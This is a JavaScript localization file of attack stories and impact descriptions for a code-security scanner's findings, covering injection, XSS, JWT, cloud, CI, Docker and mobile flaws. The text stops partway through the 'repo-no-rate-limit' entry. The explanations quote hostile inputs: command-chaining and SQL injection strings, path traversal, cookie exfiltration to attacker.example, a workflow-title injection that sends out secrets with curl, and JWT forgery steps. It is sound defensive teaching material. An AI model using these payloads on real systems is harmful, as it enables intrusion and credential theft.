// English text for js/explain.js: attack stories, impact, plain versions, definitions, checks,
// reference labels and the comments inside the code examples.

const S_LEAK = 'Bots read public GitHub commits in real time and recognize keys by their format, such as the «AKIA» prefix for AWS, «ghp_» for GitHub or «sk_live_» for Stripe. An exposed key is tested within minutes (for example, with «aws sts get-caller-identity») and used from the attacker’s infrastructure, without touching your server. Deleting the line is not enough: it remains in the Git history, in forks and in clones.';
const S_SQLI = {
  attack: 'Requirement: a parameter that reaches the query text unfiltered. In a numeric field such as «id», sending «1 OR 1=1» makes the condition always true and returns every row; with «UNION SELECT» other tables are read, and in a login form, «\' OR \'1\'=\'1\' --» skips the password check. If the response shows no data, it is still extracted with blind techniques (time-based or error-based). Tools such as sqlmap automate it.',
  impact: 'An attacker could take a copy of the whole database (names, emails, hashed passwords, addresses), modify or delete information, or sign in as any user, including the administrator.',
};
const S_CMDI = {
  attack: 'Requirement: an outside value that reaches the command as text. Shell metacharacters («;», «|», «&&», «$( )», «`») chain commands: if a feature pings the IP the user types, «8.8.8.8; cat /etc/passwd» runs both. Even if the output is not shown, it is confirmed with a delay («; sleep 10») or a request to an attacker’s server, and the usual next step is a reverse shell to control the machine.',
  impact: 'An attacker could do on the server everything the application can: read the stored keys and passwords, install malware, use the machine to attack others or wipe everything.',
};
const S_XSS = {
  attack: 'Requirement: attacker-controlled data that reaches the HTML without escaping. If it is reflected from the URL (reflected XSS), it is enough to send the victim a link with «"><img src=x onerror=…>» in the parameter; if it is stored, like a comment (stored XSS), it runs in the browser of everyone who sees it. The code runs in your website’s origin: it reads cookies that are not HttpOnly, makes requests with the victim’s session and can change the page.',
  impact: 'An attacker could steal the session of whoever views the page and get into their account without knowing the password, act on their behalf (change their email, send messages, make purchases) or show them a fake login form inside the website itself.',
};
const S_PATH = {
  attack: 'Requirement: the path is built from request data without being normalized. Sequences such as «../../.env» or «..%2f..%2fetc/passwd» climb out of the allowed folder; an absolute path («/etc/passwd») also works when joined with path.join() or os.path.join(), because they discard what came before. Common targets are .env, config.php, SSH keys and /proc/self/environ.',
  impact: 'An attacker could read internal files on the server: the configuration with the database passwords, cloud service keys or the application’s own code, and use them to go further.',
};
const S_DESER = {
  attack: 'Requirement: the deserialized data comes from outside (a cookie, an uploaded file, a queue message). The attacker prepares a payload with objects whose code runs when they are rebuilt: in Python, a __reduce__ that calls os.system; in Java, gadget chains from common libraries, generated with ysoserial; in PHP, magic methods such as __wakeup or __destruct. The code runs during deserialization, before the application can validate anything.',
  impact: 'A single crafted file is enough to take control of the server, with the same permissions as the application, and reach its data, keys and passwords.',
};
const S_TLS_OFF = {
  attack: 'It is a man-in-the-middle attack. Requirement: being on the connection’s path, for example on the same Wi-Fi (with ARP spoofing) or controlling DNS. The attacker presents their own certificate, which the application accepts because it does not verify it, and with tools such as mitmproxy decrypts, reads and modifies all the traffic before forwarding it to the real server.',
  impact: 'An attacker on the same network could read passwords, sessions and personal data, and even modify the responses the application receives without anyone detecting it.',
};
const S_CLEAR = {
  attack: 'Requirement: being on the connection’s path (the same Wi-Fi, the router, the provider). HTTP traffic is read in the clear with Wireshark and modified on the fly with mitmproxy or bettercap: capturing cookies and passwords, or injecting a script into the responses. Even if the website offers HTTPS, without HSTS the first HTTP request allows the connection to be downgraded (SSL stripping).',
  impact: 'Passwords, sessions and personal data could be stolen, or the content users see could be modified.',
};
const S_MASS = {
  attack: 'The attacker repeats a legitimate request, such as “Edit profile”, adding fields the form does not send but that exist in the model: «"role": "admin"», «"isAdmin": true», «"balance": 99999» or «"ownerId": …». The names are inferred from API responses, from the documentation or by trying the usual ones. If the code saves the whole object, those fields are written too.',
  impact: 'An unprivileged user could become an administrator or modify data they should not be able to touch, such as their balance, the price of an order or the owner of a resource.',
};
const S_BOLA = {
  attack: 'It is broken object level authorization (BOLA, also called IDOR). With their own session, the attacker changes the identifier in the request, «/orders/1042» to 1041, 1040…, and receives other users’ records. With a script (or Burp Suite’s Intruder) they go through every identifier in minutes. UUIDs make it harder, but do not prevent it if they appear in other responses.',
  impact: 'An attacker could see all users’ data (orders, invoices, messages, documents) and, if the same route allows changes or deletion, alter it too.',
};
const S_DEBUG = {
  attack: 'It is enough to trigger an error on purpose: a parameter of an unexpected type, a quote in a field or a path that does not exist. The error page shows the stack trace (files, lines, library versions), sometimes the SQL query that failed and, in some frameworks, the environment variables. The versions are used to look up known flaws (CVEs) and the paths to fine-tune other attacks.',
  impact: 'An attacker would get a map of how the application is built and, if the error shows keys or passwords, direct access.',
};
const S_FILE = 'No technique is needed: cloning the repository, or any of its forks, and opening the file is enough. Tools such as trufflehog or gitleaks also scan the whole Git history, so a file deleted in the latest commit is still reachable in earlier ones.';

export const STORY_EN = {
  'secret-aws': { attack: S_LEAK, impact: 'An attacker could start servers charged to the account, for example to mine cryptocurrency, running up bills of thousands in a single night; read or delete the files and databases hosted on AWS and, if the key has broad permissions, take over the whole account.' },
  'secret-github': { attack: S_LEAK, impact: 'An attacker could read the private repositories, delete them or, worst of all, add malicious code to the projects, which would reach everyone who uses them.' },
  'secret-stripe': { attack: S_LEAK, impact: 'An attacker could make charges, refunds and transfers from the account, and view customers’ data and payments.' },
  'secret-ai': { attack: S_LEAK, impact: 'Third parties could use the account for their own projects, with the bill charged to its owner. They could also exhaust the usage limit and leave the application without service.' },
  'secret-slack': { attack: S_LEAK, impact: 'An attacker could read private conversations and files in the workspace or send messages as the bot. A fake message that seems to come from inside the company is a very convincing deception.' },
  'secret-google': {
    attack: 'Google keys (the «AIza» prefix) usually live in client code, so they can be extracted from the website or the app even if the repository is private. Without HTTP referrer, app or API restrictions, the key works from any origin: calling the API with «?key=AIza…» is enough to spend your quota or, if it has data access, read the data.',
    impact: 'An attacker could use it from their own website or server and consume the project’s quota, with charges on Google Cloud for services such as Maps or Translate. If the key gives access to data, they could also read it.',
  },
  'secret-private-key': { attack: S_LEAK, impact: 'An attacker could impersonate the website, log into servers that accept that key or sign software and documents on its owner’s behalf.' },
  'secret-db-url': { attack: S_LEAK, impact: 'If the database is reachable from the Internet, an attacker could connect directly, bypassing the application, and read, modify or delete all the data.' },
  'secret-hardcoded': { attack: S_LEAK, impact: 'Whoever sees it can get into the service it protects and, if that password is also used elsewhere, there too.' },
  'secret-jwt': {
    attack: 'A JWT is a bearer token: the server grants access to whoever presents it. Copying it and sending it in the «Authorization: Bearer …» header is enough. It can also be decoded without knowing the signing key (for example, on jwt.io) to see the user («sub»), the permissions and the expiry date («exp»).',
    impact: 'An attacker could get into that user’s account without knowing their password. If it belongs to an administrator or a service account, they would also have its permissions.',
  },
  'secret-entropy': { attack: S_LEAK, impact: 'If it is a real key or password, whoever copies it can use the service it belongs to on its owner’s behalf. If it turns out to be public or test data, there is no problem.' },

  'inj-eval': {
    attack: 'Requirement: some outside data reaches eval(). In Node.js, an input such as «require("child_process").execSync("id")» runs commands on the server; in the browser, «fetch("//attacker.example/?c="+document.cookie)» sends the victim’s cookies away. Filtering the input with lists of forbidden words does not work: there are too many ways to write the same code.',
    impact: 'On the server, it would allow data to be read, modified or deleted, or programs to be installed. In the browser, it would allow users’ sessions to be stolen.',
  },
  'inj-new-function': {
    attack: 'Requirement: the function body is built with outside data (a parameter, a stored template, a configuration value). Closing the expression and adding another, for example «0);fetch("//attacker.example/"+document.cookie);(0», is enough to run arbitrary code with the application’s privileges.',
    impact: 'In the browser, it would allow users’ sessions to be stolen or actions taken on their behalf. On the server, it could give control of the machine.',
  },
  'inj-sql-template': S_SQLI, 'inj-sql-concat': S_SQLI, 'inj-sql-python': S_SQLI, 'inj-sql-php': S_SQLI, 'inj-sql-php-concat': S_SQLI, 'inj-sql-php-interp': S_SQLI,
  'inj-cmd-js': S_CMDI, 'inj-cmd-py-shell': S_CMDI, 'inj-cmd-py-os': S_CMDI, 'inj-cmd-php': S_CMDI, 'inj-cmd-php-var': S_CMDI, 'inj-cmd-java': S_CMDI, 'inj-cmd-go': S_CMDI,
  'inj-nosql': {
    attack: 'Requirement: a request field reaches the query without its type being checked. By sending JSON, or «password[$ne]=x» in a form, a field turns from text into an object with operators: «{"user": "admin", "password": {"$ne": null}}» meets the condition without knowing the password. With «$regex» values are extracted letter by letter, and with «$where» some versions run JavaScript inside the database.',
    impact: 'An attacker could sign in as any user, including the administrator, without knowing their password, or bypass other filters to see data they should not access.',
  },
  'inj-regex-user': {
    attack: 'Patterns with nested quantifiers, such as «(a+)+$», force the backtracking engine to try an exponential number of combinations when the text almost matches («aaaa…aaa!»). In Node.js the event loop is single-threaded, so a single request blocks all the others for seconds or minutes.',
    impact: 'With a few requests, the application would stop responding for all users. No data is stolen, but the service is interrupted.',
  },
  'inj-gha-script': {
    attack: 'GitHub substitutes expressions such as «${{ github.event.issue.title }}» into the script text before the shell runs it. A title such as «x"; curl -d @$GITHUB_ENV https://attacker.example #» closes the string and adds a command. In a public repository, opening an issue is enough to trigger the workflow.',
    impact: 'An attacker could steal the repository’s secrets (deployment, cloud or package-publishing keys) and, if the workflow has write permissions, modify the code or publish fake releases.',
  },

  'xss-php-interp': S_XSS, 'xss-php-echo': S_XSS, 'xss-innerhtml': S_XSS, 'xss-insertadjacent': S_XSS, 'xss-react': S_XSS, 'xss-vue': S_XSS,
  'xss-document-write': S_XSS, 'xss-angular-bypass': S_XSS, 'xss-template-safe': S_XSS, 'xss-ruby': S_XSS,

  'ac-path-traversal-js': S_PATH, 'ac-path-traversal-py': S_PATH,
  'ac-php-include': {
    attack: '«?page=../../../../etc/passwd» reads system files, and «php://filter/convert.base64-encode/resource=config.php» returns the source code instead of running it. To run code, PHP is written into a file the server stores (an access log or an uploaded image with code inside) and then included; with allow_url_include on, an attacker’s URL is enough (remote inclusion, or RFI).',
    impact: 'An attacker could read the website’s code and configuration, passwords included, and run their own instructions on the server.',
  },
  'ac-php-include-var': {
    attack: 'Requirement: the variable’s value depends on something external (a parameter, a cookie, stored data). With «../» the file system is traversed (LFI); with wrappers such as «php://filter/convert.base64-encode/resource=config.php» the source code is read, and if allow_url_include is on, a remote URL loads the attacker’s code (RFI).',
    impact: 'Depending on the file they manage to load, an attacker could read internal files, passwords included, or run their own code on the server.',
  },
  'ac-ssrf': {
    attack: 'The typical target is the cloud metadata service at «http://169.254.169.254/latest/meta-data/»: on AWS, the «iam/security-credentials/» path returns temporary credentials (unless IMDSv2 is required). «http://localhost:port/» also works for internal dashboards, as do other schemes such as «file://» or «gopher://». Name-based filters are bypassed with redirects, decimal IPs («2130706433») or DNS that resolves to an internal IP (DNS rebinding).',
    impact: 'An attacker could obtain the cloud account’s credentials or reach internal dashboards and databases not exposed to the Internet, using the server as the way in.',
  },
  'ac-open-redirect': {
    attack: 'A link such as «https://yoursite.com/login?next=https://yoursite-login.example» gets past mail filters and the victim’s own check, because it starts with your domain. Weak checks are bypassed with «//attacker.example», «https://yoursite.com@attacker.example» or «/\\attacker.example». In OAuth, if the redirect_uri allows an open redirect, the authorization code ends up on the attacker’s server.',
    impact: 'It is a very effective phishing tool, because the deception uses the legitimate domain. In some login systems it can also be used to steal access codes.',
  },
  'ac-csrf-disabled': {
    attack: 'The browser attaches your website’s cookies to requests sent to it, even when another page starts them. The attacker publishes a page with a hidden form pointing at «https://yoursite.com/account/email» that a script submits on load, and any user with an open session who visits it changes their email without knowing. The «SameSite=Lax» cookie attribute mitigates cross-site POSTs, but not GET requests that change data.',
    impact: 'An attacker could change users’ email or password and take over their accounts, or perform on their behalf any action the website allows: purchases, transfers or configuration changes.',
  },
  'ac-firebase-open': {
    attack: 'The client configuration (apiKey, projectId, databaseURL) is public and is extracted from the website or the app. With rules such as «allow read, write: if true» a direct request is enough, no app needed: «https://<project>.firebaseio.com/.json» returns the whole Realtime Database, and the Firestore REST API lets anyone list and write collections. Scanners look for projects like this at scale.',
    impact: 'An attacker could download all users’ data, modify it or delete the whole database.',
  },
  'ac-public-bucket': {
    attack: 'Bucket names are usually inferred from the domain or appear in the website’s code («myapp-backups», «myapp-uploads»). With public read access, «https://<bucket>.s3.amazonaws.com/» lists its contents without credentials; with public write access, «aws s3 cp --no-sign-request» uploads or replaces files. Tools such as bucket-finder or GrayhatWarfare index open buckets.',
    impact: 'Documents, backups or personal data could leak. If writing is also allowed, an attacker could replace files, for example the code the website loads.',
  },
  'ac-chmod-777': {
    attack: 'Requirement: access to the server as any unprivileged user, for example through another vulnerable service. The attacker modifies a world-writable script or binary that a more privileged user runs (a root cron job, the application’s own service) and escalates privileges. In upload folders with 777 and execution enabled, they can also drop a file for the web server to run.',
    impact: 'Limited access to the server could turn into control of the application or the machine, and anyone with an account on it could modify the configuration or the data.',
  },
  'ac-gha-permissions': {
    attack: 'With «permissions: write-all» (or the broad default permissions of older repositories), the GITHUB_TOKEN can push commits, create releases and change issues and settings. If a third-party action or a dependency installed in the workflow is compromised, it reads the token from the environment or from .git/config and uses it during the run to push code without review.',
    impact: 'An attacker could plant a backdoor in the code or in the published packages, or delete and modify repository information.',
  },

  'cfg-cors-any': {
    attack: 'The same-origin policy stops one website from reading another’s responses, and CORS defines the exceptions. If the server reflects any origin in Access-Control-Allow-Origin together with «Access-Control-Allow-Credentials: true», the attacker’s page runs «fetch("https://api.yoursite.com/me", {credentials: "include"})» from the victim’s browser and reads the response with their session. With «*» the browser sends no cookies, but it still exposes whatever depends on the network, such as internal services.',
    impact: 'An outside website could read users’ data (profile, messages, orders) and act on their behalf, just because they visit it.',
  },
  'cfg-cors-default': {
    attack: 'Calling «cors()» with no options answers «Access-Control-Allow-Origin: *». The browser does not send cookies with «*», so the risk depends on how the API authenticates: if it does so by network (an intranet or an allowed IP) or through headers added by another component, an outside website can read those responses through the browser of a user who is inside.',
    impact: 'The API’s data would be within reach of third-party websites. For a public API, this may be the intended behavior.',
  },
  'cfg-flask-debug': {
    attack: 'With «debug=True», Werkzeug shows an interactive console on every error page and at «/console». It is protected by a PIN, but the PIN is computed from server data (user, application path, MAC address, machine-id) that can often be read through another flaw, such as path traversal. With the console, Python code runs with the application’s permissions.',
    impact: 'An attacker could run anything on the server: read the database, steal keys or install programs.',
  },
  'cfg-debug-true': S_DEBUG,
  'cfg-allowed-hosts': {
    attack: 'The attacker requests a password reset for the victim with «Host: attacker.example»; Django builds the email link with that domain and the victim receives a genuine email, sent by your server, with a link to the attacker’s website. If they click it, the reset token reaches the attacker, who uses it on your website to change the password. The same header can poison caches that include it in the response.',
    impact: 'An attacker can get the server itself to send a user a legitimate email with a link to the attacker’s website. If the user opens it, the attacker takes over their account.',
  },
  'cfg-cookie-insecure': {
    attack: 'Each attribute closes a different path. Without HttpOnly, an XSS reads the cookie with «document.cookie» and sends it away; without Secure, the cookie travels in any HTTP request and is captured on a shared network; without SameSite, the browser attaches it to requests started from other websites, which opens the door to CSRF. With the cookie, the attacker puts it in their browser and logs in with the victim’s session.',
    impact: 'With someone else’s cookie, an attacker would get straight into their account, without needing to know their password.',
  },
  'cfg-dir-listing': {
    attack: 'Tools such as gobuster or ffuf try thousands of common folder names (/backup, /uploads, /old, /.git) and for each one the server returns an index with all its contents. It is common to find .sql dumps, .zip files with the code or .bak files with the configuration.',
    impact: 'Copies of the database, configurations or internal documents could be downloaded.',
  },
  'cfg-docker-privileged': {
    attack: 'With --privileged the container has every kernel capability and access to the host’s devices. Once code runs inside (through any application flaw), escaping is trivial: mount the host’s disk («mount /dev/sda1 /mnt») and write to it, or use the cgroups release_agent trick to run commands on the host as root.',
    impact: 'Whoever compromises the container’s application would have full control of the machine, including the other containers and services running on it.',
  },
  'cfg-open-ssh': {
    attack: 'Scanners such as masscan or Shodan’s sweep the whole Internet in hours looking for ports such as 22 (SSH), 3389 (RDP), 3306, 5432 or 27017 (databases). As soon as one shows up, attempts begin with common or leaked passwords (brute force and credential stuffing) and with exploits for versions with known flaws.',
    impact: 'If an attacker guesses a password or the service has a known flaw, they would get into the server or the database. Even if they do not, the service will receive constant attempts.',
  },
  'cfg-php-errors': S_DEBUG,

  'crypto-tls-off': S_TLS_OFF,
  'crypto-weak-hash': {
    attack: 'For passwords: with the users table leaked, hashcat on a single GPU tries tens of billions of MD5 hashes per second, with dictionaries and rules, and common passwords also appear in precomputed tables if there is no salt. For integrity: MD5 collisions are generated in seconds and SHA-1 already has chosen-prefix collisions (SHAttered), so two different files with the same hash can be crafted.',
    impact: 'If the database leaks, most users’ passwords would be recovered quickly, and people often reuse them elsewhere. If used to check files, a tampered one could pass as the original.',
  },
  'crypto-weak-cipher': {
    attack: 'DES has a 56-bit key that can be brute-forced with hardware anyone can afford, and RC4 has statistical biases that allow repeated plaintext to be recovered. In ECB mode, identical blocks produce identical ciphertext, so patterns show and blocks can be reordered or swapped without knowing the key. Neither authenticates the data, so a modification goes unnoticed.',
    impact: 'Data considered protected could be read, or modified without detection.',
  },
  'crypto-weak-random': {
    attack: 'Math.random(), Python’s random or PHP’s rand() are non-cryptographic pseudo-random generators: from a few outputs their internal state is rebuilt (there are tools for V8’s xorshift128+ or Python’s Mersenne Twister) and the next values are computed. The attacker requests several tokens for their own account, works out the state and predicts the reset token that will be sent to the victim.',
    impact: 'An attacker could guess other people’s codes and take over their accounts or bypass verification codes.',
  },
  'crypto-http': S_CLEAR,

  'auth-jwt-none': {
    attack: 'The attacker decodes their own token (Base64URL), changes its content, for example «"role": "admin"» or another user’s «sub», puts «{"alg": "none"}» in the header and removes the signature, leaving the trailing dot: «header.payload.». The library accepts the token without checking anything. Variants such as «None» or «NONE» get past some filters.',
    impact: 'An attacker could sign in as any user, including the administrator, without a password.',
  },
  'auth-jwt-noverify': {
    attack: 'A JWT’s content is only Base64URL-encoded, not encrypted. The attacker decodes their token, changes the «sub», the role or the expiry date («exp»), re-encodes it with any signature and sends it. If the signature is not checked («verify=False», «verify_signature: False») or «exp» is ignored, the server accepts it.',
    impact: 'An attacker could impersonate other users or keep access indefinitely.',
  },
  'auth-jwt-decode-js': {
    attack: 'The jsonwebtoken function «jwt.decode()» returns the content without validating the signature. If authorization relies on that result, the attacker forges a token with «"role": "admin"» signed with any key (or unsigned) and the application treats it as genuine.',
    impact: 'An unprivileged user, or someone without an account, could obtain administrator permissions.',
  },
  'auth-jwt-weak-secret': {
    attack: 'With HS256 the signature is an HMAC with the secret key, so a single valid token (the attacker’s own) is enough to try keys offline: «hashcat -m 16500» or jwt_tool run through dictionaries of common secrets («secret», «changeme») in seconds. If the key is in public code, not even that is needed. With it, tokens are signed with any «sub» or role.',
    impact: 'An attacker could impersonate any user, including the administrator.',
  },
  'auth-default-creds': {
    attack: 'There are public lists of default credentials by product (SecLists, the vendors’ own databases), and scanners such as Nuclei or Hydra try them automatically against thousands of login pages a day. No technique is needed: the first attempt usually works.',
    impact: 'An attacker could get in as administrator in a matter of seconds.',
  },

  'int-pickle': S_DESER, 'int-yaml': S_DESER, 'int-php-unserialize': S_DESER, 'int-java-deser': S_DESER, 'int-node-serialize': S_DESER,
  'int-sri': {
    attack: 'It is a supply chain attack. If the CDN or the package author’s account is compromised, the script is replaced with one carrying added code, such as a Magecart-style card skimmer. Without Subresource Integrity, the browser does not compare the hash and runs it in your website’s origin. It has already happened at scale, as with polyfill.io in 2024.',
    impact: 'If the file were replaced with a malicious one, it would run in every visitor’s browser and could steal their sessions, passwords or card details at checkout.',
  },
  'int-gha-unpinned': {
    attack: 'A Git tag can be moved to another commit. If someone takes over the action author’s account, or the author acts in bad faith, they move «v1» to a commit with malicious code and every workflow using it runs it on its next execution, with access to its secrets. It happened in 2025 with tj-actions/changed-files, which dumped the secrets of thousands of repositories into their logs.',
    impact: 'The workflow’s secrets could be stolen or what is published could be tampered with.',
  },
  'int-gha-prt': {
    attack: 'It is the pattern known as a “pwn request”. The attacker opens a pull request from a fork changing a file the workflow runs (a test script, package.json with a postinstall, a Makefile). Because the workflow checks out the head of the PR and runs in the base repository’s context, that code runs with a GITHUB_TOKEN that has write permissions and with the secrets, and can send them away.',
    impact: 'An attacker could steal all the repository’s secrets, modify the code or publish fake releases.',
  },
  'docker-add-url': {
    attack: 'ADD with a URL downloads the file on every build without verifying its integrity. If the origin server is compromised, the domain expires and someone else registers it, or the download goes over HTTP and is intercepted, a tampered version is delivered, ends up inside the image and runs in production.',
    impact: 'Malicious code could end up inside the containers running in production.',
  },
  'docker-latest': {
    attack: 'No attacker is needed for there to be a problem: «latest» is a moving tag, so each build may bring a base with unreviewed changes. If the published image is compromised (for example, a stolen Docker Hub account) or an image with a similar name is used (typosquatting), the next build inherits it. Pinning the digest (@sha256:…) is the only thing that guarantees the same image.',
    impact: 'Builds that cannot be reproduced, and vulnerabilities or failures that appear overnight without anything having changed.',
  },
  'docker-secret-env': {
    attack: 'ENV values stay in the image configuration and ARG values in its layer history, even if they are deleted later. With access to the image (a public registry, a leaked copy or a compromised node), «docker history --no-trunc» or «docker inspect» show the secret in plain text, and tools such as dive go through it layer by layer.',
    impact: 'Whoever downloads the image would have access to the service that secret protects.',
  },

  'log-sensitive': {
    attack: 'Logs are copied to many places with laxer controls than the database: monitoring services (Datadog, Sentry, CloudWatch), backups, support tickets or the laptop of whoever is debugging. Access to any of them, or an exposed log dashboard (Kibana without authentication is a classic case), is enough to search for «password=» or «Bearer » and pull out credentials in plain text.',
    impact: 'Theft of credentials and personal data, and possible legal trouble for breaching data protection rules (such as the GDPR) or card payment rules (PCI DSS).',
  },
  'exc-empty-catch': {
    attack: 'Requirement: the empty block wraps a check. If the validation of a token, a permission or a signature throws an exception on malformed data (a truncated token, an unexpected type), the empty catch swallows it and execution carries on down the “all good” path. The attacker tries odd inputs until they find the one that causes the error.',
    impact: 'Security checks that are bypassed without anyone detecting it, and attacks that leave no trace in the logs.',
  },
  'exc-bare-except': {
    attack: 'A bare «except:» catches any exception, including unexpected ones (and even KeyboardInterrupt or SystemExit). If the check doing the protecting throws an error on malformed input, the program carries on without having done it and without leaving a record, just like an empty catch.',
    impact: 'Checks that are bypassed without leaving a trace.',
  },
  'exc-stack-leak': { attack: S_DEBUG.attack, impact: S_DEBUG.impact },

  'mob-android-debuggable': {
    attack: 'With «debuggable=true», «adb shell run-as <package>» gives access to the app’s private files without root, and a debugger (JDWP) or Frida can be attached to read memory, change variables and bypass checks such as license or root detection. All it takes is the phone with USB debugging turned on.',
    impact: 'An attacker could steal the data and sessions the app stores, or modify its behavior, for example to skip a payment.',
  },
  'mob-android-backup': {
    attack: 'With brief physical access to an unlocked phone, «adb backup -f app.ab <package>» extracts the app’s data without root (on Android versions that allow it), and it is converted to tar with tools such as android-backup-extractor. The user’s cloud backups also include those files. Session tokens, SQLite databases and preferences come out of them.',
    impact: 'An attacker could use the user’s session on another device or read the data the app stores.',
  },
  'mob-android-cleartext': S_CLEAR,
  'mob-android-provider-exported': {
    attack: 'Requirement: a malicious app installed on the same phone, without any special permission. It queries the provider by its URI («content://<authority>/…») through a ContentResolver, or from adb with «content query --uri …». If the provider builds SQL queries from the parameters, it is also vulnerable to SQL injection. Drozer automates the search for exposed providers.',
    impact: 'Other apps installed on users’ phones could read or modify this app’s data.',
  },
  'mob-webview-js-bridge': {
    attack: 'Requirement: the WebView loads content you do not control (an ad, an external link, a page over HTTP modified on the way or an XSS on your own website). That JavaScript calls the exposed methods directly, for example «window.Android.getToken()». On Android before 4.2 (API 17), any public method was also reachable by reflection and allowed running code.',
    impact: 'A website could obtain data from the app, such as the user’s session, or act on their behalf.',
  },
  'mob-webview-file-access': {
    attack: 'With setAllowFileAccessFromFileURLs or setAllowUniversalAccessFromFileURLs, a page loaded from «file://» can read other files with XMLHttpRequest and send them away. Requirement: the app opens HTML controlled by the attacker (a downloaded file or an intent from another app). That HTML reads «file:///data/data/<package>/shared_prefs/…» or the databases and sends them to its server.',
    impact: 'An attacker could steal the databases, sessions and preferences the app stores on the phone.',
  },
  'mob-world-readable': {
    attack: 'Requirement: a malicious app on the same phone, without special permissions. It reads the file’s path directly («/data/data/<package>/shared_prefs/…»), or modifies it if writable to inject values your app will trust. These modes are deprecated since Android 4.2 and throw SecurityException from Android 7 onwards.',
    impact: 'Other installed apps could read or modify this app’s data.',
  },
  'mob-ssl-error-proceed': S_TLS_OFF,
  'mob-trust-all-certs': S_TLS_OFF,
  'mob-ios-ats': S_CLEAR,
  'mob-insecure-storage': {
    attack: 'These stores are plain files inside the app’s sandbox (XML in SharedPreferences, plist in UserDefaults, SQLite or files in AsyncStorage). They are read on a rooted or jailbroken phone, from an unencrypted backup or with a forensic analysis of the device. The copied token works on another device until it expires.',
    impact: 'An attacker could steal users’ sessions or credentials and get into their accounts from another device.',
  },
  'mob-ios-keychain-always': {
    attack: 'With the «Always» class, Keychain items are not encrypted with the key derived from the passcode, so they are available while the device is locked. With a stolen or lost phone, forensic or jailbreak tools (such as keychain-dumper) extract them without knowing the passcode.',
    impact: 'Whoever gets hold of the phone could steal the passwords and sessions the app stores.',
  },
  'mob-no-obfuscation': {
    attack: 'The APK is downloaded (from the store or mirror websites), decompiled with jadx or apktool and yields code almost identical to the original, with class and method names intact. That way the server URLs, API keys, payment logic or root checks are found in minutes, modified, and the app re-signed for redistribution. Obfuscation does not prevent it, but it makes it much slower.',
    impact: 'Pirated or tampered copies of the app, and an easier time finding flaws or keys inside it.',
  },

  'api-mass-assign-js': S_MASS, 'api-mass-assign-rails': S_MASS, 'api-mass-assign-php': S_MASS,
  'api-serializer-all-fields': { attack: S_MASS.attack, impact: `${S_MASS.impact} Your API could also return internal fields, such as each user’s password hash or permissions.` },
  'api-unbounded-limit': {
    attack: 'The attacker sends «?limit=10000000» (or pageSize, per_page…) and repeats the request in parallel. The database reads and sorts millions of rows, and the server tries to serialize them in memory until it runs out. It is a denial of service that needs no botnet, and it also serves to extract the whole table in a few requests (scraping).',
    impact: 'The service could go down or become very slow for everyone, and infrastructure costs could soar. It also makes it easy to download all the data in a few requests.',
  },
  'api-graphql-introspection': {
    attack: 'A single query «{ __schema { types { name fields { name } } } }» returns the full schema, including admin mutations or fields the interface does not use. Tools such as GraphQL Voyager draw it, and InQL or graphw00f automatically generate the queries to test each operation.',
    impact: 'An attacker would discover hidden or sensitive functions much faster.',
  },
  'api-graphql-no-limits': {
    attack: 'GraphQL lets relations be nested: «{ user { friends { friends { friends { … } } } } }». Without depth or cost limits, a query of a few kilobytes multiplies the results at every level and forces the server to resolve millions of nodes. With aliases («a1: user(…) a2: user(…)…») or batching several queries in one request it is amplified further, and per-request limits are bypassed.',
    impact: 'An attacker could leave the service unresponsive with very little effort.',
  },
  'api-admin-no-auth': {
    attack: 'Admin routes have predictable names (/admin, /api/admin, /internal, /manage), and tools such as ffuf or gobuster try them with dictionaries in seconds; they also show up in the frontend’s JavaScript. If the route requires neither authentication nor a role (CWE-306), it answers an anonymous request the same way it answers the administrator.',
    impact: 'Anyone could use the administration functions: view or delete users, export data or change the configuration.',
  },
  'api-bola-js': S_BOLA, 'api-bola-py': S_BOLA,

  'file-env': { attack: S_FILE, impact: 'Whoever opens it would have access to everything those keys protect: the database, payment services, email or the cloud.' },
  'file-key': { attack: S_FILE, impact: 'If it is a real key, it would allow impersonating the server, logging into machines over SSH or signing on its owner’s behalf.' },
  'file-credentials': { attack: S_FILE, impact: 'Whoever opens it would have access to the services whose credentials are in the file.' },
  'file-db': { attack: S_FILE, impact: 'If it contains real data, users’ personal data or passwords would be exposed. In that case, notifying the breach under the GDPR could also be mandatory.' },

  'repo-no-security-md': {
    attack: 'It is not an attack in itself. Whoever finds a flaw looks for a responsible disclosure channel (SECURITY.md, security.txt or GitHub’s private reports). If there is none, they usually report it in a public issue, where anyone can read it before a fix exists, or do not report it at all.',
    impact: 'Someone who finds a flaw might not know whom to report it to and publish it before there is time to fix it.',
  },
  'repo-no-dep-updates': {
    attack: 'After an advisory (CVE or GHSA) is published, proofs of concept usually appear within days, along with scanners that look for the affected versions by their fingerprint (headers, paths, static files). The gap between the advisory and the update is the attack window, and without automatic alerts that window depends on someone reviewing dependencies by hand.',
    impact: 'Known, easy-to-exploit flaws could stay unfixed for months.',
  },
  'repo-no-lockfile': {
    attack: 'Without a lockfile, each «npm install» resolves the ranges (^1.2.0) to the newest published version, including indirect dependencies. If someone publishes a malicious version of any of them (after stealing the author’s account, as happened with event-stream or ua-parser-js), the next install includes it, and its postinstall scripts run with the environment variables of the machine or the CI.',
    impact: 'Malicious code could end up in the application or the CI system, with access to the environment’s keys. Also, each machine may end up with different versions and it is hard to know what is installed.',
  },
  'deps-wildcard': {
    attack: 'Dependencies with «*», «latest» or a Git URL without a fixed commit resolve to whatever is published at install time. Whoever controls the package or the repository (its author, someone who steals their account or whoever registers an expired domain) can publish new code and it will be installed without any change in your repository.',
    impact: 'Malicious code could end up in the application without anyone having reviewed it.',
  },
  'deps-unpinned-py': {
    attack: 'Without «==» (or a lockfile with hashes), pip resolves each dependency to the newest compatible version, so a flawed or tampered version is installed as soon as it is published. Also, scanners such as RepoShield or pip-audit cannot know which version will be used, so they cannot warn about known vulnerabilities.',
    impact: 'Each machine could install different versions, and a vulnerable one could go unnoticed.',
  },
  'docker-root': {
    attack: 'Once code runs in the application (through any other flaw), the attacker is already root inside the container: they can install tools, read every mounted secret and change the application. If host volumes are also mounted, the Docker socket (/var/run/docker.sock) or a runtime vulnerability (such as CVE-2019-5736 in runc), being root makes escaping to the server easier.',
    impact: 'A minor flaw in the application would turn into full control of the container and, in some cases, of the server.',
  },
  'repo-no-helmet': {
    attack: 'Each missing header leaves a technique available. Without Content-Security-Policy, an XSS runs any script and sends it to any domain; without X-Frame-Options or frame-ancestors, another website loads yours in a transparent iframe so the user clicks where they cannot see (clickjacking); without Strict-Transport-Security, the first visit over HTTP allows the connection to be downgraded (SSL stripping).',
    impact: 'It is not a flaw in itself, but it greatly increases the impact of others, such as XSS or session theft.',
  },
  'repo-no-rate-limit': {
